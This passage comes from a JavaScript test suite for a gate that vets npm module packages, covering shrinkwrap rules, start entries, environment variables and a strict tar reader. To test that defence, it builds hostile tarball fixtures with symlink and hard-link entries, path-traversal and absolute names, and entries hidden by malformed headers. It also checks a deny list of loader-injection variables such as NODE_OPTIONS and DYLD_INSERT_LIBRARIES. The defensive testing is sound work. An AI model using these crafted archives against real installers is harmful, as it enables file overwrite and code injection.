  twice.packages['node_modules/fsevents/node_modules/leaf'] = { ...twice.packages['node_modules/leaf'] };
  assert.deepEqual(listedCounts(twice, manifest), { packages: pinned + 1, installScripts: ['fsevents@2.3.3', 'leaf@1.0.5'] }, 'one name@version at two places counts twice and is written once');
  const rootless = structuredClone(shrinkwrap);
  delete rootless.packages[''];
  assert.throws(() => listedCounts(rootless, manifest), (error) => error instanceof PinRefusal && /has no root entry \(""\) under packages, so it does not say the module is the list's root: a shrinkwrap with no root entry is refused.*\(listen-fire refuses it as NODE_MODULE_TREE_DIFFERS\)/.test(error.message));
  const [printed, ...more] = listedEntries({ manifest: { name: '@listen-fire/mod', version: '1.0.0', engines: { node: '>=24.20.0 <25' } }, shrinkwrap, integrity: SRI('m'), bytes: 10, hosts: ['api.example.com'], starts: [{ file: 'lf-external.yaml', slot: 'ocr' }], source: 'https://github.com/acme/mod', revision: 'abc1234' });
  assert.equal(more.length, 0);
  assert.deepEqual(printed, { role: 'ocr', entry: { hosts: ['api.example.com'], node: { package: '@listen-fire/mod', start: 'lf-external.yaml', versions: { '1.0.0': { integrity: SRI('m'), engines: '>=24.20.0 <25', packages: pinned, installedBytes: 10, installScripts: ['fsevents@2.3.3', 'leaf@1.0.5'], source: 'https://github.com/acme/mod', revision: 'abc1234' } } } } });
  for (const range of ['>=24', '>=24.20.0 <25', '^24 || ^26', '~24.1', '=24.0.0']) assert.ok(isEngines(range), range);
  for (const range of [undefined, '', '24', '>= 24', 'latest', '>=24 ||']) assert.equal(isEngines(range), false, String(range));
});

test('gate: the root entry is the module, always: counted whatever it carries and held to its install script flag; a root marked dev, optional, devOptional or peer at all, or one that is not the module\'s own name and version, is refused by name', () => {
  const manifest = { name: '@listen-fire/mod', version: '1.0.0' };
  const shrinkwrap = fixtureFile('npm-shrinkwrap.json');
  const pinned = Object.keys(shrinkwrap.packages).length;
  for (const mark of ['dev', 'optional', 'devOptional', 'peer']) {
    for (const value of [true, false]) {
      const marked = structuredClone(shrinkwrap);
      marked.packages[''][mark] = value;
      assert.throws(() => listedCounts(marked, manifest), (error) => error instanceof PinRefusal && error.message.includes(`the root entry ("") of the npm-shrinkwrap.json of @listen-fire/mod@1.0.0 carries ${mark}: the root is the module itself, which an install always places, so a root entry carrying dev, optional, devOptional or peer at all is refused`), `${mark}: ${value}`);
    }
  }
  const flagged = structuredClone(shrinkwrap);
  flagged.packages[''].hasInstallScript = true;
  assert.deepEqual(listedCounts(flagged, manifest), { packages: pinned, installScripts: ['@listen-fire/mod@1.0.0'] }, 'the root is counted and listed by the module\'s real name and version');
  const another = structuredClone(flagged);
  another.packages[''].name = 'left-pad';
  another.packages[''].version = '9.9.9';
  assert.throws(() => listedCounts(another, manifest), (error) => error instanceof PinRefusal && error.message.includes('the root entry ("") of the npm-shrinkwrap.json of @listen-fire/mod@1.0.0 names left-pad@9.9.9: the root is the module itself, so its name and version are those of the module\'s own package.json'));
  const nameless = structuredClone(shrinkwrap);
  delete nameless.packages[''].name;
  assert.throws(() => listedCounts(nameless, manifest), (error) => error instanceof PinRefusal && error.message.includes('names (no name)@1.0.0'));
  const versionless = structuredClone(shrinkwrap);
  delete versionless.packages[''].version;
  assert.throws(() => listedCounts(versionless, manifest), (error) => error instanceof PinRefusal && error.message.includes('the root is the module itself, so its name and version are those of the module\'s own package.json'));
  const notObject = structuredClone(shrinkwrap);
  notObject.packages[''] = [];
  assert.throws(() => listedCounts(notObject, manifest), (error) => error instanceof PinRefusal && error.message.includes('the root entry ("") of the npm-shrinkwrap.json of @listen-fire/mod@1.0.0 is not a JSON object'));
});

test('gate: a placed package whose shrinkwrap entry is marked dev: true is refused by name: npm leaves such an entry out of an install and the list does not count it', () => {
  const shrinkwrap = fixtureFile('npm-shrinkwrap.json');
  const pin = fixtureFile('pin.json');
  shrinkwrap.packages['node_modules/tooling'] = { version: '1.0.0', resolved: `${pin.registry}tooling/-/tooling-1.0.0.tgz`, integrity: realSri('t'), dev: true };
  const tree = pinnedTree({ shrinkwrap, manifest: fixtureFile('module-package.json'), registry: pin.registry });
  const expected = new Map([...tree.packages].map(([at, pinned]) => [at, { ...pinned, name: at.split('node_modules/').at(-1) }]));
  const whose = '@listen-fire/mod@1.0.0\'s npm-shrinkwrap.json';
  const absent = differences({ placed: {}, onDisk: new Map(), expected: new Map([...expected].filter(([at]) => at === 'node_modules/tooling')), whose });
  assert.deepEqual(absent, [], 'a dev entry npm leaves out fails nothing');
  const placed = { 'node_modules/tooling': { version: '1.0.0', integrity: realSri('t') } };
  const problems = differences({ placed, onDisk: new Map(), expected, whose }).filter((problem) => problem.includes('tooling'));
  assert.deepEqual(problems, [`one package different: npm placed tooling@1.0.0 at node_modules/tooling, which ${whose} marks dev: true; npm leaves such an entry out of an install, and the list does not count it`]);
});

test('gate: a placed package.json is read as npm reads it: a leading byte order mark dropped, then parsed; one that still is not a JSON object is refused by name, never read as no scripts', () => {
  const folder = fs.realpathSync(scratch());
  const bom = Buffer.from([0xef, 0xbb, 0xbf]);
  put(folder, 'node_modules/leaf/package.json', '{"name":"leaf","version":"1.0.0","scripts":{"postinstall":"node -e 0"}}');
  fs.writeFileSync(path.join(folder, 'node_modules/leaf/package.json'), Buffer.concat([bom, Buffer.from('{"name":"leaf","version":"1.0.0","scripts":{"postinstall":"node -e 0"}}')]));
  assert.deepEqual(packagesOnDisk(folder).get('node_modules/leaf'), { name: 'leaf', version: '1.0.0' }, 'the mark is dropped, then it is parsed');
  const shrinkwrap = { name: '@listen-fire/mod', version: '1.0.0', packages: { '': {}, 'node_modules/leaf': { version: '1.0.0' } } };
  const placed = { 'node_modules/leaf': { name: 'leaf', version: '1.0.0' } };
  const problems = hiddenInstallScripts({ folder, placed, shrinkwrap, name: '@listen-fire/mod' });
  assert.equal(problems.length, 1, 'the script behind the mark is seen');
  assert.match(problems[0], /leaf@1\.0\.0 at node_modules\/leaf declares an install script \(its package\.json names postinstall\)/);
  for (const bytes of ['[1]', '{"name":', '', 'null']) {
    fs.writeFileSync(path.join(folder, 'node_modules/leaf/package.json'), Buffer.concat([bom, Buffer.from(bytes)]));
    assert.throws(() => placedManifest(folder, 'node_modules/leaf'), (error) => error instanceof PinRefusal && error.message.includes('the package.json npm placed at node_modules/leaf is not a JSON object (read as npm reads it, a leading byte order mark dropped)'), bytes);
    assert.throws(() => packagesOnDisk(folder), (error) => error instanceof PinRefusal && error.message.includes('node_modules/leaf is not a JSON object'), bytes);
    assert.throws(() => hiddenInstallScripts({ folder, placed, shrinkwrap, name: '@listen-fire/mod' }), (error) => error instanceof PinRefusal && error.message.includes('node_modules/leaf is not a JSON object'), bytes);
  }
});

test('the module\'s CONTRIBUTING says the one counting rule, and that the list\'s check and listen-fire add hold the entry to it', () => {
  const text = fs.readFileSync(path.join(here, 'templates', 'process.CONTRIBUTING.md'), 'utf8');
  assert.ok(text.includes("the number of entries under `packages` of the module's own shrinkwrap: the root, which is the module itself, and every other entry not marked `dev: true`; an optional package counts, whether or not npm places it on a person's machine"), 'the count, in the rule\'s words');
  assert.ok(text.includes('A shrinkwrap with no root entry (`""`), a root that carries `dev`, `optional`, `devOptional` or `peer` at all, or a root whose `name` or `version` is not the one in the module\'s `package.json` is refused; so is a placed package whose entry is marked `dev: true`.'), 'the root rules');
  assert.ok(text.includes('the SET of those counted entries whose shrinkwrap entry declares install scripts (`hasInstallScript`), each written `name@version` (one that sits at two places is written once), sorted'), 'the install script list, in the rule\'s words');
  assert.match(text, /The modules list's check and `listen-fire add` hold the entry to the same two counts \(both land in the same release\)/);
});

test('gate: the lfNode block is read as listen-fire reads it (hosts_agree at 008ed11927), its hosts held to the host name grammar the list entry is held to', () => {
  const of = (lfNode) => lfNodeOf({ name: '@listen-fire/mod', version: '1.0.0', ...(lfNode === undefined ? {} : { lfNode }) });
  assert.deepEqual(of({ reaches: ['api.example.com', 'a-1.b'] }), { hosts: ['api.example.com', 'a-1.b'] });
  assert.deepEqual(of({ reachesAnyHost: true }), { hosts: undefined });
  for (const [block, pattern] of [
    [undefined, /has no "lfNode" block/],
    [[], /has an "lfNode" that is not an object/],
    [{}, /must hold exactly one of "reaches" and "reachesAnyHost"; it holds neither/],
    [{ reaches: ['a.b'], reachesAnyHost: true }, /it holds both/],
    [{ reachesAnyHost: 'yes' }, /reachesAnyHost must be true/],
    [{ reaches: [] }, /reaches must be a list of host names, at least one/],
    [{ reaches: 'a.b' }, /reaches must be a list of host names/],
    [{ reaches: ['API.example.com'] }, /reaches names "API\.example\.com", which is not a host name/],
    [{ reaches: ['-a.b'] }, /names "-a\.b"/],
    [{ reaches: [`${'a'.repeat(64)}.b`] }, /which is not a host name/],
  ]) {
    const { problem } = of(block);
    assert.match(problem ?? '', pattern, JSON.stringify(block));
    assert.match(problem, /\(listen-fire refuses it as NODE_MODULE_HOSTS_DIFFER\)$/);
  }
  for (const host of ['a', 'a.b', '1.2.3.4', 'x--y.example']) assert.ok(isHostName(host), host);
  for (const host of ['', 'a..b', 'a.', 'A', 'a_b', 'a b', `${'a'.repeat(250)}.bcd`]) assert.equal(isHostName(host), false, host);
});

test('gate: an install entry is held to what a start of the module checks (node_start.rs at 008ed11927): a role, [node, <file in the package>], an env that changes nothing node loads', () => {
  const folder = fs.realpathSync(scratch());
  const pkg = path.join(folder, 'node_modules/@listen-fire/mod');
  put(pkg, 'dist/serve.js', '');
  put(folder, 'node_modules/dep-a/index.js', '');
  const entry = (lines) => ['name: mod', 'kind: core', 'slot: ocr', 'command: [node, node_modules/@listen-fire/mod/dist/serve.js]', ...lines, ''].join('\n');
  const problems = (text, file = 'lf-external.yaml') => {
    for (const old of fs.readdirSync(pkg).filter((name) => name.endsWith('.yaml'))) fs.rmSync(path.join(pkg, old));
    put(pkg, file, text);
    return startProblems({ folder, name: '@listen-fire/mod' });
  };
  assert.deepEqual(problems(entry(['# a comment', 'settings:', '  - { name: a, label: "b: c" }', 'env:', '  GOOGLE_CLOUD_QUIET: "1"'])), []);
  assert.deepEqual(problems(entry(['env: { LANG: C }']), 'lf-external.ocr.yaml'), []);
  for (const [text, pattern] of [
    [entry([]).replace('kind: core', 'kind: adapter'), /says it is a "adapter", not a module that fills a role.*NODE_MODULE_ROLE_DIFFERS/],
    [entry([]).replace('slot: ocr\n', ''), /says it is a core module with no slot.*NODE_MODULE_ROLE_DIFFERS/],
    [entry([]).replace('command: [node, ', 'command: [bash, '), /gives the command \["bash", .*not \[node, <a file in the package>, \.\.\.\].*NODE_MODULE_START_UNREADABLE/],
    [entry([]).replace('command: [node, ', 'command: [node, --require, '), /gives the command \["node", "--require", \.\.\.\]/],
    [entry([]).replace('command: [node, node_modules/@listen-fire/mod/dist/serve.js]', 'command:\n  - node\n  - x.js'), /cannot be read by this check: `command` is not one flow list/],
    [entry([]).replace('dist/serve.js', 'dist/none.js'), /starts "node_modules\/@listen-fire\/mod\/dist\/none\.js", which is not there.*NODE_MODULE_START_UNREADABLE/],
    [entry([]).replace('node_modules/@listen-fire/mod/dist/serve.js', 'node_modules/dep-a/index.js'), /which leads to node_modules\/dep-a\/index\.js, outside its package's folder.*NODE_MODULE_START_OUTSIDE/],
    [entry([]).replace('node_modules/@listen-fire/mod/dist/serve.js', 'node_modules/@listen-fire/mod/dist'), /outside its package's folder|NODE_MODULE_START_OUTSIDE/],
    [entry(['env:', '  node_path: /x']), /sets "node_path" in `env`.*NODE_MODULE_ENV_REFUSED/],
    [entry(['env: { DYLD_INSERT_LIBRARIES: /x }']), /sets "DYLD_INSERT_LIBRARIES"/],
    [entry(['env:', '  MODULE_TOKEN: x']), /sets "MODULE_TOKEN"/],
    [entry([]).replace('command: [node, node_modules/@listen-fire/mod/dist/serve.js]', 'url: http://127.0.0.1:1/'), /gives no `command` of the form/],
    [entry(['url: http://127.0.0.1:1/']), /needs exactly one of `command`, `url`, `module` or `component`/],
    [entry([]).replace('name: mod\n', ''), /gives no `name`/],
    // Rust's Path::join replaces the folder with an absolute path, so listen-fire reads the path from the root of the machine.
    [entry([]).replace('[node, node_modules/', '[node, /node_modules/'), /starts "\/node_modules\/@listen-fire\/mod\/dist\/serve\.js", which is not there when read as listen-fire reads an absolute path, from the root of this machine.*NODE_MODULE_START_UNREADABLE/],
  ]) {
    const found = problems(text);
    assert.equal(found.length, 1, `${text}\n${found.join('\n')}`);
    assert.match(found[0], pattern, text);
  }
  fs.rmSync(path.join(pkg, 'lf-external.yaml'));
  assert.match(startProblems({ folder, name: '@listen-fire/mod' }).join('\n'), /holds no install entry \(lf-external\.yaml\) at its top/);
  for (const name of ['NODE_OPTIONS', 'ld_preload', 'Path', 'LF_HOST_TOKEN']) assert.equal(maySet(name), false, name);
  for (const name of ['LANG', 'LF_OTHER', 'NODEX']) assert.equal(maySet(name), true, name);
});

test('gate: the packed file is read the way listen-fire add reads it (files_in at f63fae2122); a name twice but for case, a node_modules folder, a link, a `..` part, a pax size that differs and a file past the limit are each refused by name', () => {
  const plain = [{ name: 'package/', type: '5' }, { name: 'package/package.json', body: '{"name":"x"}' }, { name: 'index.js', prefix: 'package', body: '1' }];
  const files = filesIn(rawTarball(plain), ['package.json', 'index.js']);
  assert.equal(files.get('package.json').toString(), '{"name":"x"}');
  assert.equal(files.get('index.js').toString(), '1', 'a ustar prefix is part of the name');
  const refused = (entries, pattern, most) => assert.throws(() => filesIn(rawTarball(entries), ['package.json'], most), (error) => error instanceof PinRefusal && pattern.test(error.message), `expected ${pattern}`);
  refused([...plain, { name: 'package/INDEX.js', body: '2' }], /holds "package\/INDEX\.js" twice, or with another of the same name but for case/);
  refused([...plain, { name: 'package/lib/node_modules/x/index.js', body: '' }], /holds "package\/lib\/node_modules\/x\/index\.js", inside a node_modules folder: a package file brings no packages of its own/);
  refused([...plain, { name: 'package/link', type: '2' }], /holds "package\/link", an entry that is neither a file nor a folder \(tar type "2"\)/);
  refused([...plain, { name: 'package/a/../b.js' }], /a name with an empty, `\.` or `\.\.` part/);
  refused([{ name: 'other/package.json', body: '{}' }], /which is not inside its top folder package\//);
  refused([...plain, { name: 'PaxHeader', type: 'x', body: '12 size=999\n' }, { name: 'package/c.js', body: 'abc' }], /holds a pax extended header \(tar type "x", "PaxHeader"\)/);
  refused([...plain, { name: 'PaxHeader', type: 'x', body: '30 path=package/node_modules/y\n' }, { name: 'package/c.js', body: 'abc' }], /holds a pax extended header/);
  refused(plain, /unpacks to more than 1000 bytes, the most listen-fire reads of a package file \(LF_NODE_PACKAGE_MAX_BYTES\)/, 1000);
});

// Each place where npm's tar (node-tar) and a reader of tar files can read one file two ways: the reader refuses it by name rather than read it one way.
test('gate: the reader refuses what npm\'s tar could read otherwise: a pax extended or global header, a GNU long name or long link, a wrong header checksum, a lone zero block before more entries, more than zero blocks after the end, a second gzip member, bytes after the gzip stream, and one path twice', () => {
  const plain = [{ name: 'package/package.json', body: '{"name":"x"}' }, { name: 'package/index.js', body: '1' }];
  const refused = (bytes, pattern) => assert.throws(() => filesIn(bytes, null), (error) => error instanceof PinRefusal && pattern.test(error.message), `expected ${pattern}`);
  assert.deepEqual([...filesIn(rawTarball(plain), null).keys()], ['package.json', 'index.js']);
  // The records npm's tar takes the last of (path=) and the ones it ignores alike: no pax header is read at all.
  refused(rawTarball([{ name: 'PaxHeader/package.json', type: 'x', body: '22 path=package/dist/a.js\n30 path=package/lf-external.yaml\n' }, ...plain]), /holds a pax extended header \(tar type "x", "PaxHeader\/package\.json"\), which an npm or pnpm pack of a package does not write and readers read differently/);
  refused(rawTarball([{ name: 'PaxHeader', type: 'x', body: '20 mtime=1700000000\n' }, ...plain]), /holds a pax extended header/);
  refused(rawTarball([{ name: 'pax_global_header', type: 'g', body: '20 mtime=1700000000\n' }, ...plain]), /holds a pax global header \(tar type "g"/);
  refused(rawTarball([{ name: '././@LongLink', type: 'L', body: 'package/lf-external.yaml\0' }, ...plain]), /holds a GNU long name \(tar type "L"/);
  refused(rawTarball([{ name: '././@LongLink', type: 'K', body: 'package/x\0' }, ...plain]), /holds a GNU long link \(tar type "K"/);
  refused(rawTarball([plain[0], { ...plain[1], checksum: 1 }]), /holds "package\/index\.js" with a header \(at byte 1024\) that is not what npm pack or pnpm pack write: its checksum field \(bytes 148 to 156\) holds "000001 \\u0000" where npm pack \(npm 11\.21\.3\) writes "010\d\d\d \\u0000"/);
  const hidden = rawTarball([{ name: 'package/lf-external.yaml', body: 'hidden' }], { gzip: false });
  refused(rawTarball(plain, { end: Buffer.concat([Buffer.alloc(512), hidden]) }), /holds a lone zero block followed by more of the archive, which npm's tar reads on past/);
  refused(rawTarball(plain, { end: Buffer.concat([Buffer.alloc(1024), hidden]) }), /holds more than zero blocks after the end of its archive/);
  refused(rawTarball(plain, { end: Buffer.alloc(0) }), /ends without the two zero blocks that end a tar archive/);
  assert.deepEqual([...filesIn(rawTarball(plain, { end: Buffer.alloc(10240) }), null).keys()], ['package.json', 'index.js'], 'zero blocks after the end, as tar pads to a record, are read');
  refused(Buffer.concat([rawTarball(plain), rawTarball([{ name: 'package/lf-external.yaml', body: 'second' }])]), /holds \d+ bytes after its gzip stream \(a second gzip member, or other bytes\)/);
  refused(Buffer.concat([rawTarball(plain), Buffer.from('trailing')]), /holds 8 bytes after its gzip stream/);
  refused(rawTarball([...plain, { name: 'package/index.js', body: '2' }]), /holds "package\/index\.js" twice/);
});

// The three headers of the last reread's N-1, and the earlier rounds' list, each one byte or one field away from what npm pack and pnpm pack write.
const gunzipped = (bytes) => zlib.gunzipSync(bytes);
const headerFault = (entries, pattern) => assert.throws(() => filesIn(rawTarball(entries), null), (error) => error instanceof PinRefusal && pattern.test(error.message), `expected ${pattern}`);

test('gate: the reader reads the real npm pack and the real pnpm pack of one package, whole, the same way', () => {
  const read = (file) => filesIn(fs.readFileSync(path.join(here, 'fixtures/real-packs', file)), null);
  const fromNpm = read('npm-11.21.3-probe.tgz');
  const fromPnpm = read('pnpm-9.5.0-probe.tgz');
  const deep = 'lib/a-rather-long-folder-name-for-this-test/another-long-folder-name-that-goes-on/a-file-with-a-long-name.js';
  assert.deepEqual([...fromNpm.keys()].sort(), ['LICENSE', 'README.md', 'dist/a.js', 'dist/run.sh', deep, 'package.json'].sort());
  assert.deepEqual([...fromPnpm.entries()].sort(), [...fromNpm.entries()].sort().map(([name, bytes]) => [name, name === 'package.json' ? fromPnpm.get(name) : bytes]), 'both tools pack the same files, the package.json aside (pnpm moves publishConfig)');
  // The test's own writer makes both forms, and the reader takes both.
  const plain = [{ name: 'package/package.json', body: '{"name":"x"}' }, { name: 'package/dist/run.sh', body: '#!/bin/sh\n', mode: 0o755 }, { name: 'index.js', prefix: 'package', body: '1' }];
  for (const form of ['npm', 'pnpm']) assert.deepEqual([...filesIn(rawTarball(plain.map((entry) => ({ ...entry, form }))), null).keys()], ['package.json', 'dist/run.sh', 'index.js'], `the ${form} form`);
});

test('gate: one rule for a header: byte for byte what the reader itself writes from its name, prefix, size, type and mode; the reread\'s three cases and each field of the form are refused by name', () => {
  const plain = [{ name: 'package/package.json', body: '{"name":"x"}' }];
  const field = (name, from, to) => new RegExp(`with a header \\(at byte 1024\\) that is not what npm pack or pnpm pack write: its ${name} field \\(bytes ${from} to ${to}\\)`);
  const second = (entry) => [...plain, { name: 'package/index.js', body: '1', ...entry }];
  // 1. The checksum field of 8 octal digits and no NUL or space, which node-tar reads as 12 bytes, type byte included, and then skips the entry.
  const trial = gunzipped(rawTarball(second({})));
  const rightSum = parseInt(trial.subarray(1024 + 148, 1024 + 154).toString('latin1'), 8);
  headerFault(second({ checksumField: Buffer.from(rightSum.toString(8).padStart(8, '0'), 'latin1') }), field('checksum', 148, 156));
  headerFault(second({ checksumField: Buffer.from(`${rightSum.toString(8).padStart(6, '0')}\0 `, 'latin1') }), field('checksum', 148, 156));
  headerFault(second({ checksumField: Buffer.from(`${rightSum.toString(8).padStart(6, '0')}  `, 'latin1') }), field('checksum', 148, 156));
  // 2. A folder entry with a size, which node-tar reads as size 0, so that the entry in its body is one it unpacks.
  const hiddenEntry = rawTarball([{ name: 'package/lf-external.yaml', body: 'hidden' }], { end: Buffer.alloc(0), gzip: false });
  headerFault([...plain, { name: 'package/dist', type: '5', size: 1024, body: hiddenEntry }], field('size', 124, 136));
  assert.deepEqual([...filesIn(rawTarball([...plain, { name: 'package/dist/', type: '5' }]), null).keys()], ['package.json'], 'a folder of size 0 is read');
  // 3. A prefix under another magic, which node-tar does not use; and every other magic and version.
  headerFault(second({ name: 'package/lf-external.yaml', prefix: 'package/dist/decoy', magic: 'ustar ', version: ' \0' }), field('magic', 257, 263));
  headerFault(second({ magic: 'ustar\0', version: '01' }), field('version', 263, 265));
  headerFault(second({ magic: '\0\0\0\0\0\0', version: '\0\0' }), field('magic', 257, 263));
  headerFault(second({ magic: 'USTAR\0' }), field('magic', 257, 263));
  // The other fields of the form, each bent.
  headerFault(second({ edit: (header) => header.write('0000001\0', 108) }), field('user id', 108, 116));
  headerFault(second({ edit: (header) => header.write('0000001\0', 116) }), field('group id', 116, 124));
  headerFault(second({ edit: (header) => header.write('00000000001\0', 136) }), field('modification time', 136, 148));
  headerFault(second({ edit: (header) => header.write('package/x', 157) }), field('link name', 157, 257));
  headerFault(second({ edit: (header) => header.write('root', 265) }), field('user name', 265, 297));
  headerFault(second({ edit: (header) => header.write('wheel', 297) }), field('group name', 297, 329));
  headerFault(second({ edit: (header) => header.write('000001 \0', 329) }), field('device major number', 329, 337));
  headerFault(second({ edit: (header) => header.write('000001 \0', 337) }), field('device minor number', 337, 345));
  headerFault(second({ edit: (header) => header.write('z', 505) }), field('the padding after the prefix', 500, 512));
  headerFault(second({ edit: (header) => header.write('z', 50) }), field('name', 0, 100));
  headerFault(second({ edit: (header) => header.write('0644\0\0\0\0', 100) }), field('mode', 100, 108));
  headerFault(second({ mode: 0o777 }), /holds "package\/index\.js" with a header \(at byte 1024\) that is not what npm pack or pnpm pack write: its mode field \(bytes 100 to 108\) holds mode 000777, where npm pack and pnpm pack write 000644 or 000755/);
  headerFault(second({ mode: 0o4755 }), /its mode field .* holds mode 004755/);
  // A size written another way: with a plus sign, a trailing NUL where pnpm writes none, a space in front, or one digit wider than either tool writes.
  headerFault(second({ edit: (header) => header.write('+0000000001\0', 124) }), /a tar entry's size is not a number/);
  headerFault(second({ edit: (header) => header.write(' 0000000001\0', 124) }), field('size', 124, 136));
  headerFault(second({ edit: (header) => header.write('000000000001', 124) }), field('size', 124, 136));
  headerFault(second({ type: '\0' }), /an entry that is neither a file nor a folder \(tar type "\\u0000"\)/);
  // The bytes after an entry's data up to the block boundary, and after the end: zero, or refused.
  const withPadding = gunzipped(rawTarball(plain));
  withPadding[512 + 12] = 0x41;
  assert.throws(() => filesIn(zlib.gzipSync(withPadding), null), (error) => error instanceof PinRefusal && /holds "package\/package\.json" with bytes after its data that are not zero, in the block it ends in/.test(error.message));
  const longEnd = rawTarball(plain, { end: Buffer.alloc(1024 + 700) });
  assert.deepEqual([...filesIn(longEnd, null).keys()], ['package.json'], 'only zero bytes after the two zero blocks, of any length, are read');
  const lateByte = gunzipped(longEnd);
  lateByte[lateByte.length - 3] = 1;
  assert.throws(() => filesIn(zlib.gzipSync(lateByte), null), (error) => error instanceof PinRefusal && /holds more than zero blocks after the end of its archive/.test(error.message));
});

// Every byte of one valid header, each flipped to a few other values with the checksum made again: the result is refused, or it is another entry list
// that the reader then judges whole. None is accepted as the list it was before the flip, which is the one way a reader and npm's tar could disagree.
test('gate: a header with any one byte flipped is refused, or is read as a different entry list (never the same one)', () => {
  const entries = [{ name: 'package/package.json', body: '{"name":"x"}' }, { name: 'package/index.js', body: '1' }];
  const valid = gunzipped(rawTarball(entries));
  const listOf = (tar) => JSON.stringify([...filesIn(zlib.gzipSync(tar), null)].map(([name, bytes]) => [name, bytes.toString('latin1')]));
  const before = listOf(valid);
  const flips = [0x00, 0x20, 0x30, 0x31, 0x37, 0x55, 0x78, 0xff];
  let cases = 0;
  let refused = 0;
  let different = 0;
  const kinds = new Set();
  for (let position = 0; position < 512; position++) {
    for (const value of flips) {
      if (valid[position] === value) continue;
      const tar = Buffer.from(valid);
      tar[position] = value;
      // The checksum is made again, as npm writes it, unless the flip is in the checksum field itself.
      if (position < 148 || position >= 156) {
        tar.fill(0x20, 148, 156);
        let sum = 0;
        for (let index = 0; index < 512; index++) sum += tar[index];
        tar.write(`${sum.toString(8).padStart(6, '0')} \0`, 148, 'latin1');
      }
      cases += 1;
      let after;
      try {
        after = listOf(tar);
      } catch (error) {
        if (!(error instanceof PinRefusal)) throw error;
        refused += 1;
        continue;
      }
      assert.notEqual(after, before, `byte ${position} set to ${value} was read as the list it was before`);
      different += 1;
      kinds.add(position);
    }
  }
  console.log(`header byte flips: 512 positions x ${flips.length} values = ${cases} cases (a value equal to the byte is skipped); ${refused} refused, ${different} read as a different entry list, at ${kinds.size} positions, 0 the same`);
  assert.equal(refused + different, cases);
  assert.ok(refused > different, 'most flips are refused');
});

test('gate: the reader reads a real npm pack whole, a long path in its ustar prefix included', { skip: NO_NPM }, () => {
  const folder = scratch();
  const deep = 'lib/a-rather-long-folder-name-for-this-test/another-long-folder-name-that-goes-on/a-file-with-a-long-name.js';
  put(folder, 'package.json', JSON.stringify({ name: 'probe', version: '1.0.0', files: ['lib'] }));
  put(folder, deep, 'module.exports = 1;\n');
  const home = scratch();
  const packed = spawnSync('npm', ['pack', '--pack-destination', home, '--ignore-scripts'], { cwd: folder, encoding: 'utf8', env: { ...process.env, HOME: home, npm_config_cache: path.join(home, 'cache'), npm_config_offline: 'true', npm_config_userconfig: path.join(home, 'npmrc') } });
  assert.equal(packed.status, 0, packed.stderr);
  const files = filesIn(fs.readFileSync(path.join(home, 'probe-1.0.0.tgz')), null);
  assert.deepEqual([...files.keys()].sort(), [deep, 'package.json'].sort());
});

test('pack check: a packed file is read strictly before anything is unpacked; a symbolic link entry, a hard link entry and a path that climbs out are each refused by name, and nothing is written outside the scratch folder', () => {
  const root = packRoot({ shrinkwrap: goodShrinkwrap() });
  const outside = path.join(root, 'outside');
  fs.mkdirSync(outside);
  const good = [{ name: 'package/', type: '5' }, { name: 'package/package.json', body: '{"name":"x"}' }];
  const cases = [
    ['a symbolic link entry', [...good, { name: 'package/link', type: '2' }, { name: 'package/link/escape.txt', body: 'written through the link' }], /holds "package\/link", an entry that is neither a file nor a folder \(tar type "2"\)/],
    ['a hard link entry', [...good, { name: 'package/hard', type: '1' }, { name: 'package/hard', body: 'written through the link' }], /holds "package\/hard", an entry that is neither a file nor a folder \(tar type "1"\)/],
    ['a path that climbs out', [...good, { name: 'package/../../outside/escape.txt', body: 'written outside' }], /holds "package\/\.\.\/\.\.\/outside\/escape\.txt", a name with an empty, `\.` or `\.\.` part/],
    ['an absolute path', [...good, { name: `${outside}/escape.txt`, body: 'written outside' }], /which is not inside its top folder package\//],
  ];
  for (const [what, entries, said] of cases) {
    const file = path.join(root, 'given.tgz');
    fs.writeFileSync(file, rawTarball(entries));
    const out = path.join(root, 'work', 'out');
    fs.rmSync(path.join(root, 'work'), { recursive: true, force: true });
    const ran = spawnSync(process.execPath, [path.join(root, 'scripts/pack-module.mjs'), path.join(root, 'modules/procy'), out, '--packed', file], { cwd: root, encoding: 'utf8' });
    assert.notEqual(ran.status, 0, `${what}: ${ran.stdout}`);
    assert.match(ran.stderr, said, what);
    assert.deepEqual(fs.readdirSync(out), ['packed.tgz'], `${what}: nothing is unpacked once a file is refused`);
    assert.deepEqual(fs.readdirSync(outside), [], `${what}: nothing written outside the scratch folder`);
    assert.ok(!fs.existsSync(path.join(root, 'work', 'escape.txt')) && !fs.existsSync(path.join(root, 'escape.txt')), `${what}: nothing written above it`);
  }
});

test('the release path unpacks a packed file with no tar of its own: verify-module.sh, pack-module.mjs, publish-module.sh and push-component.sh run no tar', () => {
  for (const file of ['verify-module.sh', 'pack-module.mjs', 'publish-module.sh', 'push-component.sh']) {
    const code = fs.readFileSync(path.join(here, file), 'utf8').split('\n').filter((line) => !/^\s*(#|\/\/)/.test(line)).join('\n');
    assert.ok(!/\btar\b/.test(code), `${file} runs tar: ${code.split('\n').filter((line) => /\btar\b/.test(line)).join(' | ')}`);
  }
});

// A module folder as the verify job's checkout holds it, and the files of a packed file that match it; `change` edits the packed files.
function judgedWorld(change = () => {}) {
  const folder = path.join(fs.realpathSync(scratch()), 'modules/procy');
  const committed = {
    name: '@listen-fire/procy', version: '1.0.0', license: 'Apache-2.0', main: 'index.ts', types: 'index.ts', lfNode: { reaches: ['api.procy.example'] },
    bin: { 'lf-procy': './dist/serve.js' }, dependencies: { leaf: '^1.0.0' }, files: ['dist', 'lf-external.yaml', 'npm-shrinkwrap.json'],
    publishConfig: { access: 'public', main: './dist/index.js', types: './dist/index.d.ts', exports: { '.': './dist/index.js' } },
  };
  put(folder, 'package.json', JSON.stringify(committed));
  put(folder, 'lf-external.yaml', 'name: procy\n');
  put(folder, 'README.md', '# procy\n');
  const list = Buffer.from('{"made":"here"}\n');
  const files = new Map([
    ['package.json', Buffer.from(JSON.stringify(packedManifestOf(committed)))], ['lf-external.yaml', Buffer.from('name: procy\n')], ['README.md', Buffer.from('# procy\n')],
    ['npm-shrinkwrap.json', list], ['dist/index.js', Buffer.from('1')], ['dist/deep/more.js', Buffer.from('2')],
  ]);
  change({ files, committed, folder });
  return { folder, files, list, committed };
}

test('judge: the packed file is the commit; pack rewrites only publishConfig\'s fields, and every other file is the committed file, the list made here, or built output', () => {
  const clean = judgedWorld();
  assert.deepEqual(problemsWith(clean), []);
  // pnpm pack copies the repository root's LICENSE into a package that has none: allowed with the root file's bytes, and only that file.
  const licensed = judgedWorld(({ files, folder }) => {
    put(path.dirname(path.dirname(folder)), 'LICENSE', 'the root licence\n');
